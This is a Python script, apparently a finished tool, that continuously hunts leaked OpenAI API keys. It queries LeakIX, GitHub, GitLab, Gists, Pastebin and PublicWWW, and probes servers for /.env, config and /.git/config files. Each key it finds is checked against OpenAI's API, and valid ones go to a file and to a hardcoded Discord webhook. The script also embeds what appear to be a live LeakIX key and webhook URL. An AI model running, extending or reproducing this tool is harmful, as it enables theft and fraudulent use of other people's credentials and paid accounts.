import requests
import re
import time
from urllib.parse import urlparse, urljoin, quote, unquote
from bs4 import BeautifulSoup
import json
from typing import Set, List, Dict
import concurrent.futures
from datetime import datetime, timedelta
import random
import urllib3
from collections import defaultdict
import threading
import os
import hashlib
import pickle

urllib3.disable_warnings()

class ContinuousKeyHunter:
    def __init__(self, leakix_key: str, webhook_url: str):
        self.leakix_key = leakix_key
        self.webhook_url = webhook_url
        self.discord_user_id = "969070848386400316"

        self.found_keys: Set[str] = set()
        self.valid_keys: Set[str] = set()
        self.urls_to_scan: Set[str] = set()
        self.scanned_urls: Set[str] = set()
        self.searched_queries: Set[str] = set()  # Track what we've searched
        self.stats = defaultdict(int)
        self.print_lock = threading.Lock()
        self.current_page = defaultdict(int)  # Track pagination

        # Load cache
        self.load_cache()

        # Blacklist
        self.blacklisted_keys = {
            'sk-xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx',
            'sk-proj-xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx',
            'sk-1234567890abcdef1234567890abcdef',
            'sk-test1234567890abcdef1234567890abcdef1234567890ab',
        }

        self.test_patterns = [
            'example', 'test', 'demo', 'sample', 'dummy', 'fake', 
            'xxx', 'your', 'here', 'replace', 'placeholder',
            'changeme', 'updateme', 'configure'
        ]

        self.user_agents = [
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36",
            "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36",
            "curl/7.68.0",
            "python-requests/2.31.0",
            "Wget/1.21.3"
        ]

        self.session = requests.Session()

        # Key patterns
        self.key_patterns = [
            re.compile(r'\bsk-[a-zA-Z0-9]{48}\b'),
            re.compile(r'\bsk-proj-[a-zA-Z0-9]{48}\b'),
            re.compile(r'\bsk-[a-zA-Z0-9]{32}\b'),
            re.compile(r'OPENAI_API_KEY\s*=\s*["\']?(sk-[a-zA-Z0-9]{32,48})["\']?'),
            re.compile(r'openai\.api_key\s*=\s*["\']?(sk-[a-zA-Z0-9]{32,48})["\']?'),
            re.compile(r'Authorization["\']?\s*:\s*["\']?Bearer\s+(sk-[a-zA-Z0-9]{32,48})["\']?'),
            re.compile(r'api[_-]?key["\']?\s*:\s*["\']?(sk-[a-zA-Z0-9]{32,48})["\']?', re.I),
        ]

        # Dynamic query generators
        self.query_templates = [
            lambda: f'OPENAI_API_KEY timestamp:>{(datetime.now() - timedelta(hours=random.randint(1, 24))).strftime("%Y-%m-%d")}',
            lambda: f'openai_api_key port:{random.choice([80, 443, 3000, 8080, 5000, 8000])}',
            lambda: f'"sk-proj-" country:{random.choice(["US", "GB", "DE", "FR", "CA", "AU", "JP", "IN", "BR", "NL"])}',
            lambda: f'OPENAI_API_KEY service:{random.choice(["http", "https", "ssh", "ftp", "mongodb", "mysql", "postgresql"])}',
            lambda: f'openai cloud:{random.choice(["aws", "gcp", "azure", "digitalocean", "linode"])}',
            lambda: f'"sk-" asn:{random.choice(["AS16509", "AS15169", "AS8075", "AS13335", "AS14061"])}',
            lambda: f'filename:{random.choice([".env", "config.json", "settings.py", "config.js"])} openai',
            lambda: f'OPENAI_API_KEY {random.choice(["production", "prod", "staging", "live"])}',
            lambda: f'openai_api_key ext:{random.choice(["json", "yml", "yaml", "toml", "ini", "conf"])}',
            lambda: f'"sk-" {random.choice(["leaked", "exposed", "accident", "commit", "push"])}',
        ]

        self.github_query_templates = [
            lambda: f'OPENAI_API_KEY created:>{(datetime.now() - timedelta(hours=random.randint(1, 48))).strftime("%Y-%m-%d")}',
            lambda: f'filename:{random.choice([".env", ".env.production", ".env.local", "config.json"])} openai',
            lambda: f'"sk-proj-" language:{random.choice(["Python", "JavaScript", "TypeScript", "Go", "Java"])}',
            lambda: f'openai_api_key stars:>{random.randint(0, 50)}',
            lambda: f'path:{random.choice(["/config", "/src", "/api", "/.github", "/backend"])} OPENAI_API_KEY',
            lambda: f'extension:{random.choice(["env", "json", "yml", "yaml"])} "sk-"',
            lambda: f'OPENAI_API_KEY pushed:>{(datetime.now() - timedelta(days=random.randint(1, 7))).strftime("%Y-%m-%d")}',
        ]

    def get_random_headers(self):
        """Get randomized headers"""
        return {
            "User-Agent": random.choice(self.user_agents),
            "Accept": "application/json,text/html,application/xhtml+xml,*/*",
            "Accept-Language": "en-US,en;q=0.9",
            "Accept-Encoding": "gzip, deflate, br",
            "DNT": "1",
            "Connection": "keep-alive",
            "Upgrade-Insecure-Requests": "1"
        }

    def send_discord_webhook(self, message: str, color: int = 0x00ff00):
        """Send message to Discord webhook"""
        try:
            payload = {
                "embeds": [{
                    "title": "🔑 OpenAI Key Hunter",
                    "description": message,
                    "color": color,
                    "timestamp": datetime.utcnow().isoformat(),
                    "footer": {
                        "text": "Key Hunter v5.0"
                    }
                }]
            }

            response = requests.post(self.webhook_url, json=payload)
            if response.status_code != 204:
                print(f"[!] Discord webhook error: {response.status_code}")
        except Exception as e:
            print(f"[!] Discord webhook error: {e}")

    def load_cache(self):
        """Load cache"""
        try:
            if os.path.exists('scanner_cache.pkl'):
                with open('scanner_cache.pkl', 'rb') as f:
                    cache = pickle.load(f)
                    self.scanned_urls = cache.get('scanned_urls', set())
                    self.found_keys = cache.get('found_keys', set())
                    self.searched_queries = cache.get('searched_queries', set())
                    print(f"[*] Loaded cache: {len(self.scanned_urls)} URLs, {len(self.found_keys)} keys")
        except:
            print("[*] Starting fresh")

    def save_cache(self):
        """Save cache"""
        try:
            cache = {
                'scanned_urls': self.scanned_urls,
                'found_keys': self.found_keys,
                'searched_queries': self.searched_queries,
                'last_run': datetime.now().isoformat()
            }
            with open('scanner_cache.pkl', 'wb') as f:
                pickle.dump(cache, f)
        except:
            pass

    def thread_safe_print(self, message: str):
        """Thread-safe printing"""
        with self.print_lock:
            print(message)

    def is_likely_real_key(self, key: str) -> bool:
        """Check if key is likely real"""
        key_lower = key.lower()

        if key in self.blacklisted_keys:
            return False

        for pattern in self.test_patterns:
            if pattern in key_lower:
                return False

        if len(set(key[3:])) < 15:
            return False

        sequential_patterns = ['12345', '23456', 'abcdef', '00000', '11111']
        if any(seq in key for seq in sequential_patterns):
            return False

        return True

    def clean_key(self, key: str) -> str:
        """Clean key"""
        key = key.strip()
        key = re.sub(r'[^a-zA-Z0-9\-]', '', key)
        return key

    def is_valid_format(self, key: str) -> bool:
        """Validate format"""
        key = self.clean_key(key)

        if not key or not key.startswith('sk-'):
            return False

        if not self.is_likely_real_key(key):
            return False

        if key.startswith('sk-proj-'):
            if len(key) != 56:
                return False
            suffix = key[8:]
            return all(c.isalnum() for c in suffix)
        else:
            if len(key) not in [35, 51]:
                return False
            suffix = key[3:]
            return all(c.isalnum() for c in suffix)

    def validate_and_notify_key(self, key: str, source: str):
        """Immediately validate and notify about a key"""
        # Send initial notification
        self.send_discord_webhook(f"🔍 **Key Found!**\nKey: `{key}`\nSource: {source}\n\n⏳ Validating...", 0xffff00)

        try:
            headers = {
                "Authorization": f"Bearer {key}",
                "Content-Type": "application/json"
            }

            # Quick validation
            response = requests.get(
                "https://api.openai.com/v1/models",
                headers=headers,
                timeout=10
            )

            if response.status_code == 200:
                # Valid key!
                self.valid_keys.add(key)
                self.save_valid_keys()

                # Get model access
                try:
                    models = response.json()
                    model_list = [m['id'] for m in models.get('data', [])]
                    has_gpt4 = any('gpt-4' in m for m in model_list)
                    access = "GPT-4" if has_gpt4 else "GPT-3.5"
                except:
                    access = "Unknown"

                # Send success notification with ping
                self.send_discord_webhook(
                    f"✅ **VALID KEY FOUND!**\n\n"
                    f"Key: `{key}`\n"
                    f"Access Level: **{access}**\n"
                    f"Source: {source}\n\n"
                    f"<@{self.discord_user_id}> NEW VALID KEY!",
                    0x00ff00
                )

                self.thread_safe_print(f"\n[!!!] VALID KEY FOUND AND NOTIFIED!")

            elif response.status_code == 429:
                # Rate limited but valid
                self.valid_keys.add(key)
                self.save_valid_keys()

                self.send_discord_webhook(
                    f"✅ **VALID KEY FOUND!** (Rate Limited)\n\n"
                    f"Key: `{key}`\n"
                    f"Source: {source}\n\n"
                    f"<@{self.discord_user_id}> NEW VALID KEY!",
                    0x00ff00
                )

            else:
                # Invalid key
                self.send_discord_webhook(
                    f"❌ **Invalid Key**\n\n"
                    f"Key: `{key}`\n"
                    f"Status: {response.status_code}\n"
                    f"Source: {source}",
                    0xff0000
                )

        except Exception as e:
            self.send_discord_webhook(
                f"⚠️ **Validation Error**\n\n"
                f"Key: `{key}`\n"
                f"Error: {str(e)}\n"
                f"Source: {source}",
                0xff0000
            )

    def extract_keys(self, text: str, source: str) -> List[str]:
        """Extract and immediately validate keys"""
        if not text:
            return []

        found = set()

        # Skip documentation
        text_lower = text.lower()
        doc_indicators = ['example', 'documentation', 'tutorial']
        doc_count = sum(1 for ind in doc_indicators if ind in text_lower)
        if doc_count > 3:
            return []

        for pattern in self.key_patterns:
            try:
                matches = pattern.findall(text)
                for match in matches:
                    if isinstance(match, tuple):
                        match = match[0]

                    cleaned = self.clean_key(match)
                    if self.is_valid_format(cleaned) and cleaned not in self.found_keys:
                        found.add(cleaned)
                        self.found_keys.add(cleaned)

                        # IMMEDIATELY validate and notify
                        self.thread_safe_print(f"\n[+] NEW KEY FOUND: {cleaned}")
                        self.validate_and_notify_key(cleaned, source)

            except:
                pass

        return list(found)

    def search_leakix_dynamic(self, cycle: int):
        """Dynamic LeakIX search - different queries each time"""
        self.thread_safe_print("\n[*] Dynamic LeakIX Search...")

        # Generate NEW queries each cycle
        num_queries = min(5 + cycle // 5, 15)  # Increase queries over time
        queries = []

        # Use templates to generate fresh queries
        for _ in range(num_queries):
            template = random.choice(self.query_templates)
            query = template()

            # Add random modifiers
            modifiers = [
                " -example -test",
                " production",
                " -demo",
                f" timestamp:>{(datetime.now() - timedelta(hours=random.randint(1, 72))).strftime('%Y-%m-%d')}",
                " NOT example",
            ]

            query += random.choice(modifiers)
            queries.append(query)

        # Also add some completely random searches
        random_words = ["env", "config", "secret", "credential", "key", "token", "auth"]
        queries.append(f"openai {random.choice(random_words)}")

        for query in queries:
            try:
                # Skip if we've searched this exact query recently
                if query in self.searched_queries and cycle < 10:
                    continue

                self.searched_queries.add(query)
                self.thread_safe_print(f"\n[>] LeakIX Query: {query}")

                # Update headers
                self.session.headers.update(self.get_random_headers())

                headers = {"api-key": self.leakix_key, "Accept": "application/json"}

                # Random pagination
                page = random.randint(0, min(cycle, 10))

                params = {
                    "q": query,
                    "scope": random.choice(["leak", "service"]),
                    "page": page,
                    "limit": 100,
                    "sort": random.choice(["date", "-date", "random"])
                }

                response = self.session.get(
                    "https://leakix.net/search",
                    headers=headers,
                    params=params,
                    timeout=30
                )

                if response.status_code == 200:
                    data = response.json()
                    results = data if isinstance(data, list) else data.get('results', [])

                    self.thread_safe_print(f"    Found {len(results)} results")

                    for item in results:
                        # Extract keys from all fields
                        for field, value in item.items():
                            if value and isinstance(value, str):
                                self.extract_keys(value, f"LeakIX {field}")

                        # Add URLs
                        host = item.get('host') or item.get('ip')
                        if host:
                            port = item.get('port', 80)
                            protocol = 'https' if port == 443 else 'http'
                            url = f"{protocol}://{host}:{port}" if port not in [80, 443] else f"{protocol}://{host}"
                            if url not in self.scanned_urls:
                                self.urls_to_scan.add(url)

                time.sleep(random.uniform(1, 3))

            except Exception as e:
                self.thread_safe_print(f"[!] LeakIX error: {e}")

    def search_github_fresh(self, cycle: int):
        """Fresh GitHub search each cycle"""
        self.thread_safe_print("\n[*] Fresh GitHub Search...")

        # Generate fresh queries
        num_queries = min(3 + cycle // 10, 10)
        queries = []

        for _ in range(num_queries):
            template = random.choice(self.github_query_templates)
            query = template()
            queries.append(query)

        # Add some trending searches
        trending_terms = [
            f"openai {datetime.now().strftime('%Y-%m')}",  # Current month
            f"OPENAI_API_KEY size:<1000",  # Small files
            f'"sk-" recently indexed',
            f'openai fork:true',  # Forked repos
        ]
        queries.extend(random.sample(trending_terms, min(2, len(trending_terms))))

        for query in queries:
            try:
                self.thread_safe_print(f"\n[>] GitHub: {query}")

                # Sort by different criteria each time
                sort_options = ["indexed", "created", "updated", ""]
                sort = random.choice(sort_options)

                url = f"https://github.com/search?q={quote(query)}&type=code"
                if sort:
                    url += f"&s={sort}"

                response = self.session.get(url, timeout=20, headers=self.get_random_headers())

                if response.status_code == 200:
                    self.extract_keys(response.text, "GitHub search")

                    soup = BeautifulSoup(response.text, 'html.parser')
                    file_links = soup.find_all('a', href=re.compile(r'/[^/]+/[^/]+/blob/'))

                    # Randomize which files we check
                    random.shuffle(file_links)

                    for link in file_links[:15]:
                        href = link['href']
                        if href.startswith('/'):
                            href = f"https://github.com{href}"

                        # Skip if already checked
                        if href in self.scanned_urls:
                            continue

                        raw_url = href.replace('github.com', 'raw.githubusercontent.com').replace('/blob/', '/')

                        try:
                            raw_resp = self.session.get(raw_url, timeout=10)
                            if raw_resp.status_code == 200 and len(raw_resp.content) < 100000:
                                self.extract_keys(raw_resp.text, f"GitHub: {raw_url.split('/')[-1]}")
                                self.scanned_urls.add(href)
                        except:
                            pass

                time.sleep(random.uniform(2, 4))

            except:
                pass

    def search_alternative_sources(self, cycle: int):
        """Search different alternative sources each cycle"""
        self.thread_safe_print("\n[*] Alternative Sources Search...")

        # Rotate through different sources
        sources = [
            self.search_pastebin,
            self.search_gitlab,
            self.search_gists,
            self.search_publicwww,
        ]

        # Pick random sources each cycle
        selected_sources = random.sample(sources, min(2, len(sources)))

        for source_func in selected_sources:
            try:
                source_func()
            except:
                pass

    def search_pastebin(self):
        """Search Pastebin"""
        self.thread_safe_print("\n[>] Searching Pastebin...")

        searches = [
            "OPENAI_API_KEY",
            "sk-proj",
            f"openai {datetime.now().strftime('%Y')}",
        ]

        for search in searches:
            try:
                url = f"https://www.google.com/search?q=site:pastebin.com+{quote(search)}"
                response = self.session.get(url, timeout=15, headers=self.get_random_headers())

                if response.status_code == 200:
                    # Extract pastebin URLs
                    urls = re.findall(r'https://pastebin\.com/[a-zA-Z0-9]+', response.text)

                    for paste_url in set(urls[:10]):
                        if paste_url not in self.scanned_urls:
                            try:
                                raw_url = paste_url.replace('pastebin.com/', 'pastebin.com/raw/')
                                raw_resp = self.session.get(raw_url, timeout=10)

                                if raw_resp.status_code == 200:
                                    self.extract_keys(raw_resp.text, f"Pastebin: {paste_url}")
                                    self.scanned_urls.add(paste_url)
                            except:
                                pass

                time.sleep(2)

            except:
                pass

    def search_gitlab(self):
        """Search GitLab"""
        self.thread_safe_print("\n[>] Searching GitLab...")

        queries = [
            "OPENAI_API_KEY",
            "filename:.env openai",
            "sk-proj",
        ]

        for query in queries:
            try:
                url = f"https://gitlab.com/search?search={quote(query)}&scope=blobs"
                response = self.session.get(url, timeout=15, headers=self.get_random_headers())

                if response.status_code == 200:
                    self.extract_keys(response.text, "GitLab search")

                time.sleep(2)

            except:
                pass

    def search_gists(self):
        """Search GitHub Gists"""
        self.thread_safe_print("\n[>] Searching GitHub Gists...")

        # Get recent gists
        try:
            url = "https://api.github.com/gists/public?per_page=100"
            response = self.session.get(url, timeout=15)

            if response.status_code == 200:
                gists = response.json()

                for gist in gists[:50]:
                    gist_id = gist['id']

                    if gist_id not in self.scanned_urls:
                        try:
                            # Get gist content
                            gist_resp = self.session.get(f"https://api.github.com/gists/{gist_id}", timeout=10)

                            if gist_resp.status_code == 200:
                                gist_data = gist_resp.json()

                                for filename, file_data in gist_data.get('files', {}).items():
                                    content = file_data.get('content', '')
                                    if content and ('openai' in content.lower() or 'sk-' in content):
                                        self.extract_keys(content, f"Gist: {filename}")

                                self.scanned_urls.add(gist_id)

                        except:
                            pass

        except:
            pass

    def search_publicwww(self):
        """Search PublicWWW"""
        self.thread_safe_print("\n[>] Searching PublicWWW...")

        queries = [
            'OPENAI_API_KEY "sk-"',
            '"sk-proj-"',
        ]

        for query in queries:
            try:
                url = f"https://publicwww.com/websites/{quote(query)}/"
                response = self.session.get(url, timeout=15, headers=self.get_random_headers())

                if response.status_code == 200:
                    self.extract_keys(response.text, "PublicWWW")

                time.sleep(2)

            except:
                pass

    def scan_urls_smart(self):
        """Smart URL scanning - prioritize new URLs"""
        new_urls = list(self.urls_to_scan - self.scanned_urls)

        if not new_urls:
            return

        # Randomize order
        random.shuffle(new_urls)

        # Take a subset
        urls_to_scan = new_urls[:50]

        self.thread_safe_print(f"\n[*] Scanning {len(urls_to_scan)} new URLs...")

        # Random paths each time
        path_groups = [
            ["/.env", "/.env.production", "/.env.local"],
            ["/config.json", "/config.js", "/settings.json"],
            ["/docker-compose.yml", "/docker-compose.yaml"],
            ["/.git/config", "/.gitignore"],
            ["/api/.env", "/api/config.json"],
            ["/backend/.env", "/backend/config.json"],
        ]

        # Select random path group
        paths = random.choice(path_groups)

        for url in urls_to_scan:
            self.scanned_urls.add(url)

            for path in paths:
                try:
                    full_url = urljoin(url, path)
                    response = self.session.get(
                        full_url, 
                        timeout=5, 
                        verify=False,
                        headers=self.get_random_headers()
                    )

                    if response.status_code == 200 and len(response.content) < 100000:
                        self.extract_keys(response.text, full_url)

                except:
                    pass

    def save_valid_keys(self):
        """Save valid keys"""
        if self.valid_keys:
            try:
                with open("keys.txt", "w") as f:
                    f.write(f"# Valid OpenAI Keys - {datetime.now()}\n\n")
                    for key in sorted(self.valid_keys):
                        f.write(f"{key}\n")

                self.thread_safe_print(f"[*] Saved {len(self.valid_keys)} valid keys")
            except:
                pass

    def run_continuous(self):
        """Run continuously with different searches each cycle"""
        print("""
╔════════════════════════════════════════════════════════════════════╗
║      CONTINUOUS OpenAI Key Hunter v6.0 - DYNAMIC SEARCH EDITION    ║
║                         Made by Zlnce                              ║
║              DIFFERENT SEARCHES EVERY CYCLE + DISCORD              ║
╚════════════════════════════════════════════════════════════════════╝
        """)

        self.send_discord_webhook("🚀 **Key Hunter Started!**\n\nDynamic scanning initiated...", 0x00ff00)

        cycle = 0
        while True:
            try:
                cycle += 1
                print(f"\n{'='*60}")
                print(f"[*] SCAN CYCLE {cycle} - {datetime.now()}")
                print(f"{'='*60}")

                # Clear old searched queries every 20 cycles
                if cycle % 20 == 0:
                    self.searched_queries.clear()
                    print("[*] Cleared search history for fresh queries")

                # Dynamic searches - different each cycle
                self.search_leakix_dynamic(cycle)
                self.search_github_fresh(cycle)
                self.search_alternative_sources(cycle)

                # Smart URL scanning
                self.scan_urls_smart()

                # Save cache
                self.save_cache()

                # Stats
                print(f"\n[*] Cycle {cycle} complete")
                print(f"[*] Total keys found: {len(self.found_keys)}")
                print(f"[*] Valid keys: {len(self.valid_keys)}")
                print(f"[*] URLs scanned: {len(self.scanned_urls)}")
                print(f"[*] Unique queries used: {len(self.searched_queries)}")

                # Random wait time
                wait_time = random.randint(45, 90)
                print(f"\n[*] Waiting {wait_time} seconds before next cycle...")
                time.sleep(wait_time)

            except KeyboardInterrupt:
                print("\n[!] Stopping...")
                self.send_discord_webhook("⏹️ **Key Hunter Stopped**\n\nManual stop by user", 0xff0000)
                break

            except Exception as e:
                print(f"\n[!] Error in cycle: {e}")
                time.sleep(30)

def main():
    LEAKIX_KEY = "iZfM_xZXh1FFUxIPw8F1sfYzoQcwBsArWowppIsmcy7S_MPB"
    WEBHOOK_URL = "https://discord.com/api/webhooks/1401511710984241172/73nAPCC1LT7SGOqEALmbUYi9k94fHwPD9IsFL7ZoodDb36o2yJyOeIjJtgMmCC-64HYg"

    hunter = ContinuousKeyHunter(LEAKIX_KEY, WEBHOOK_URL)
    hunter.run_continuous()

if __name__ == "__main__":
    main()
